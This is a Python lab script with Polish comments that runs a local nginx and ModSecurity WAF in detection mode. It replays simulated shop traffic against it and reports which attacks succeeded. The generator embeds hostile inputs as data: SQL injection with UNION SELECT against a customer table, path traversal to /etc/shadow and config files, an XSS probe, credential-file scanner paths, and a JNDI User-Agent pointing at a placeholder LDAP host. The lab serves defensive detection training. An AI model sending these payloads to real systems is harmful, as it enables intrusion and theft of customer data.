"""Lab 30/06: które próby ataku na aplikację się powiodły? Nginx + ModSecurity (OWASP CRS) + log aplikacji.

Uruchomienie:  python -I ns30_06_web_lab.py [--json] [--keep] [--logi katalog]
Wymaga Dockera. WAF działa w trybie DetectionOnly: opisuje żądania, ale ich nie blokuje. Ruch idzie tylko do 127.0.0.1.
Adresy klientów i czas zdarzeń ustawia generator (nagłówki X-Lab-*); żądania, odpowiedzi i oceny WAF są prawdziwe.
"""
import collections, http.client, json, os, random, re, shutil, subprocess, sys, tempfile, time
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote, unquote

sys.stdout.reconfigure(encoding='utf-8')
KAT, WAF, PY = Path(__file__).with_suffix(''), 'owasp/modsecurity-crs:4.31.0-nginx-alpine-202612140612', 'python:3.13-alpine'
PORT, START, C = 18086, datetime(2026, 12, 16), collections.Counter
CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/144.0.0.0 Safari/537.36'
NAPASTNIK, SKANER, JNDI, WLASNY, KONTO17 = '192.0.2.77', '198.51.100.7', '192.0.2.50', '198.51.100.200', '203.0.113.17'


def d(*a, ok=True):
    r = subprocess.run(['docker', *a], capture_output=True, text=True, encoding='utf-8')
    if ok and r.returncode:
        raise RuntimeError(' '.join(a)[:160] + '\n' + r.stderr[-1500:])
    return r.stdout


def sprzataj():
    d('rm', '-f', '-v', 'ns3006-waf', 'ns3006-app', ok=False)
    d('network', 'rm', 'ns3006', ok=False)


def ruch():
    """Lista żądań: (sekunda doby, ip, ścieżka, User-Agent, konto)."""
    R, Z = random.Random(3006), []
    z = lambda t, ip, sc, ua=CHROME, konto='': Z.append((t, ip, sc, ua, konto))
    for n in range(1, 41):                                          # zwykli klienci
        for _ in range(R.randint(2, 5)):
            t = R.uniform(7, 22) * 3600
            for sc in ['/', '/assets/app.js'] + ['/api/produkty?q=' + quote(R.choice(['stół', 'lampa', 'krzesło', 'półka', 'lampa 1'])) for _ in range(R.randint(1, 5))] + R.choice([[], ['/api/dokument?plik=regulamin.txt'], ['/api/dokument?plik=cennik.txt']]) + ['/api/profil?id=%d' % n]:
                t += R.uniform(2, 40)
                z(t, '203.0.113.%d' % n, sc, konto=str(n))
    z(40000, '203.0.113.8', '/api/produkty?q=' + quote("lampa d'Arc"), konto='8')         # apostrof w zwykłym wyszukiwaniu
    z(40012, '203.0.113.8', '/api/produkty?q=' + quote("d'Arc"), konto='8')
    z(52000, '203.0.113.30', '/api/produkty?q=' + quote('select stół union'), konto='30')
    LISTA = ['/.env', '/.git/config', '/wp-login.php', '/wp-admin/', '/phpmyadmin/', '/admin', '/backup.zip', '/server-status', '/actuator/env', '/actuator/heapdump', '/cgi-bin/test.cgi', '/config.json', '/.aws/credentials', '/vendor/phpunit/eval-stdin.php', '/shell.php',
             '/api/dokument?plik=../../../../etc/shadow', '/api/produkty?q=1%20OR%201=1', '/index.php?s=/../../etc/passwd', '/?id=%3Cscript%3Ealert(1)%3C/script%3E', '/api/dokument?plik=%252e%252e%252fkonfig']
    for i in range(400):                                            # skaner masowy: 400 żądań w 80 sekund
        z(11000 + i * .2, SKANER, LISTA[i % 20] if i < 60 else '/%s%d.%s' % (R.choice(['old', 'test', 'db', 'site']), i, R.choice(['php', 'zip', 'bak', 'sql'])), 'Mozilla/5.0 zgrab/0.x')
    for i in range(25):                                             # ładunek JNDI w nagłówku; aplikacja nie używa Log4j
        z(30000 + i * 3, JNDI, R.choice(['/', '/login', '/api/produkty?q=a']), '${jndi:ldap://192.0.2.50:1389/a}')
    for i in range(120):                                            # zgłoszony test własnego zespołu
        z(3600 + i, WLASNY, R.choice(LISTA), 'Skaner-firmowy/2.1')
    t = 70000                                                       # napastnik: powoli, zwykła przeglądarka
    for sc in ['/', '/assets/app.js', '/api/produkty?q=lampa', '/api/dokument?plik=regulamin.txt',
               '/api/produkty?q=' + quote("lampa'"), '/api/produkty?q=' + quote("lampa''"), '/api/produkty?q=' + quote("x%' ORDER BY 4-- "), '/api/produkty?q=' + quote("x%' ORDER BY 3-- "),
               '/api/produkty?q=' + quote("x%' UNION SELECT id,email,skrot FROM klienci-- "),
               '/api/dokument?plik=' + quote('../app.properties', safe=''), '/api/dokument?plik=' + quote('../../konfig/app.properties', safe=''), '/api/dokument?plik=' + quote('../konfig/app.properties', safe='')]:
        t += R.uniform(45, 240)
        z(t, NAPASTNIK, sc)
    for i in range(1, 121):                                         # zalogowany klient 17 czyta cudze profile
        z(76000 + i * 11 + R.uniform(0, 5), KONTO17, '/api/profil?id=%d' % i, konto='17')
    return sorted(Z)


def wyslij(Z):
    h = http.client.HTTPConnection('127.0.0.1', PORT, timeout=30)
    for t, ip, sc, ua, konto in Z:
        h.request('GET', sc, headers={'Host': 'sklep.example', 'User-Agent': ua, 'X-Lab-Ip': ip, 'X-Lab-Konto': konto, 'X-Lab-Czas': (START + timedelta(seconds=t)).isoformat(timespec='seconds')})
        h.getresponse().read()


def main():
    sprzataj()
    mial = {o: subprocess.run(['docker', 'image', 'inspect', o], capture_output=True).returncode == 0 for o in (WAF, PY)}
    tmp = Path(tempfile.mkdtemp(prefix='ns3006_', dir=os.environ.get('LAB_TMP')))
    try:
        for f in ('default.conf.template', 'app.py'):
            (tmp / f).write_text((KAT / f).read_text(encoding='utf-8'), encoding='utf-8', newline='\n')
        d('network', 'create', 'ns3006')
        d('run', '-d', '--name', 'ns3006-app', '--network', 'ns3006', '--network-alias', 'app', '--read-only', '--tmpfs', '/tmp', '--cap-drop', 'ALL', '-v', '%s:/app.py:ro' % (tmp / 'app.py'), PY, 'python', '-I', '/app.py')
        d('run', '-d', '--name', 'ns3006-waf', '--network', 'ns3006', '-p', '127.0.0.1:%d:8080' % PORT, '-e', 'MODSEC_RULE_ENGINE=DetectionOnly', '-e', 'MODSEC_AUDIT_LOG_RELEVANT_STATUS=.*', '-e', 'MODSEC_AUDIT_LOG_PARTS=AHZ',
          '-v', '%s:/etc/nginx/templates/conf.d/default.conf.template:ro' % (tmp / 'default.conf.template'), WAF)
        for _ in range(60):
            try:
                h = http.client.HTTPConnection('127.0.0.1', PORT, timeout=3)
                h.request('GET', '/', headers={'X-Lab-Ip': 'start'})
                if h.getresponse().status == 200:
                    break
            except (OSError, http.client.HTTPException):
                pass
            time.sleep(1)
        Z = ruch()
        wyslij(Z)
        time.sleep(2)
        wiersze = [json.loads(x) for x in d('logs', 'ns3006-waf').splitlines() if x.startswith('{')]
        app = {x['id']: x for x in map(json.loads, (l for l in d('logs', 'ns3006-app').splitlines() if l.startswith('{')))}
    finally:
        if '--keep' not in sys.argv:
            sprzataj()
            for o, byl in mial.items():
                if not byl:
                    d('rmi', o, ok=False)
        shutil.rmtree(tmp, ignore_errors=True)
    dost = [x for x in wiersze if 'uri' in x and x['ip'] != 'start']
    audyt = {x['transaction'].get('unique_id') or x['transaction'].get('id'): x['transaction'] for x in wiersze if 'transaction' in x}
    if '--logi' in sys.argv:
        k = Path(sys.argv[sys.argv.index('--logi') + 1])
        for n, w in (('dostep.jsonl', dost), ('waf.jsonl', [{'id': i, 'reguly': t.get('messages')} for i, t in audyt.items()]), ('aplikacja.jsonl', app.values())):
            (k / n).write_text('\n'.join(json.dumps(x, ensure_ascii=False) for x in w), encoding='utf-8')
    W = analiza(Z, dost, audyt, app)
    print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))


NAZWY = {NAPASTNIK: 'napastnik', SKANER: 'skaner', JNDI: 'jndi', WLASNY: 'własny test', KONTO17: 'konto 17'}


def analiza(Z, dost, audyt, app):
    reg = lambda x: [m['details']['ruleId'] for m in audyt.get(x['id'], {}).get('messages', []) if not m['details']['ruleId'].startswith(('949', '959', '980'))]
    ocena = lambda x: max([int(y) for m in audyt.get(x['id'], {}).get('messages', []) for y in re.findall(r'Total Score: (\d+)', m['message'])] or [0])
    W = {'wyslane': len(Z), 'dostep': len(dost), 'waf_transakcje': len(audyt), 'app': len(app)}
    alarm = [x for x in dost if ocena(x) >= 5]
    W['waf_alarmy'] = len(alarm)
    W['waf_wg_zrodla'] = dict(C(NAZWY.get(x['ip'], 'klienci') for x in alarm))
    W['zrodla'] = {}
    for ip, n in [*NAZWY.items(), (None, 'klienci')]:
        g = [x for x in dost if (x['ip'] == ip if ip else x['ip'] not in NAZWY)]
        W['zrodla'][n] = {'zadania': len(g), 'statusy': dict(C(str(x['status']) for x in g)), 'sciezki': len({x['uri'] for x in g}), 'waf': sum(ocena(x) >= 5 for x in g), 'od': min(x['czas'] for x in g)[11:], 'do': max(x['czas'] for x in g)[11:]}
    W['klienci_waf'] = [[unquote(x['uri']), x['status'], reg(x), ocena(x)] for x in alarm if x['ip'] not in NAZWY]
    naiwne = [x for x in dost if x['status'] == 200 and re.search(r"(?i)\.\.|union|select|<script|/etc/|\.env|\.git|wp-|phpmyadmin|jndi|%27|'|or%201=1", x['uri'] + x['ua'])]
    W['naiwne_200'] = len(naiwne)
    spa = C(x['bajty'] for x in dost if x['ip'] == SKANER and x['status'] == 200).most_common(1)[0]
    W['spa'] = list(spa)
    W['naiwne_bez_spa'] = [[NAZWY.get(x['ip'], 'klienci'), unquote(x['uri']), x['bajty'], app[x['id']].get('wiersze')] for x in naiwne if x['bajty'] != spa[0]]
    W['napastnik'] = [[x['czas'][11:], unquote(x['uri']), x['status'], x['bajty'], ocena(x), len(reg(x)), {k: v for k, v in app[x['id']].items() if k in ('wiersze', 'spoza_tabeli', 'plik', 'poza_katalogiem', 'blad')}] for x in dost if x['ip'] == NAPASTNIK]
    W['bledy_500'] = [[NAZWY.get(x['ip'], 'klienci'), unquote(x['uri'])] for x in dost if x['status'] == 500]
    sz = [x['bajty'] for x in dost if x['uri'].startswith('/api/produkty') and x['status'] == 200 and x['ip'] not in NAZWY]
    W['rozmiar_szukaj_klienci'] = [min(sz), sorted(sz)[len(sz) // 2], max(sz)]
    prawda = {'sql': [x for x in dost if app[x['id']].get('spoza_tabeli')], 'plik': [x for x in dost if app[x['id']].get('poza_katalogiem') and x['status'] == 200], 'cudzy': [x for x in dost if app[x['id']].get('cudzy') and x['status'] == 200]}
    W['prawda'] = {k: [len(v), dict(C(NAZWY.get(x['ip'], 'klienci') for x in v)), sum(ocena(x) >= 5 for x in v)] for k, v in prawda.items()}
    W['plik_proby_poza'] = sum(bool(a.get('poza_katalogiem')) for a in app.values())
    prof = collections.defaultdict(set)
    for x in dost:
        if x['uri'].startswith('/api/profil'):
            prof[x['ip']].add(x['uri'])
    W['profile_na_ip'] = C(len(v) for v in prof.values()).most_common()
    W['reguly_top'] = [[k, v] for k, v in C(r for x in alarm for r in reg(x)).most_common(8)]
    return W


if __name__ == '__main__':
    main()
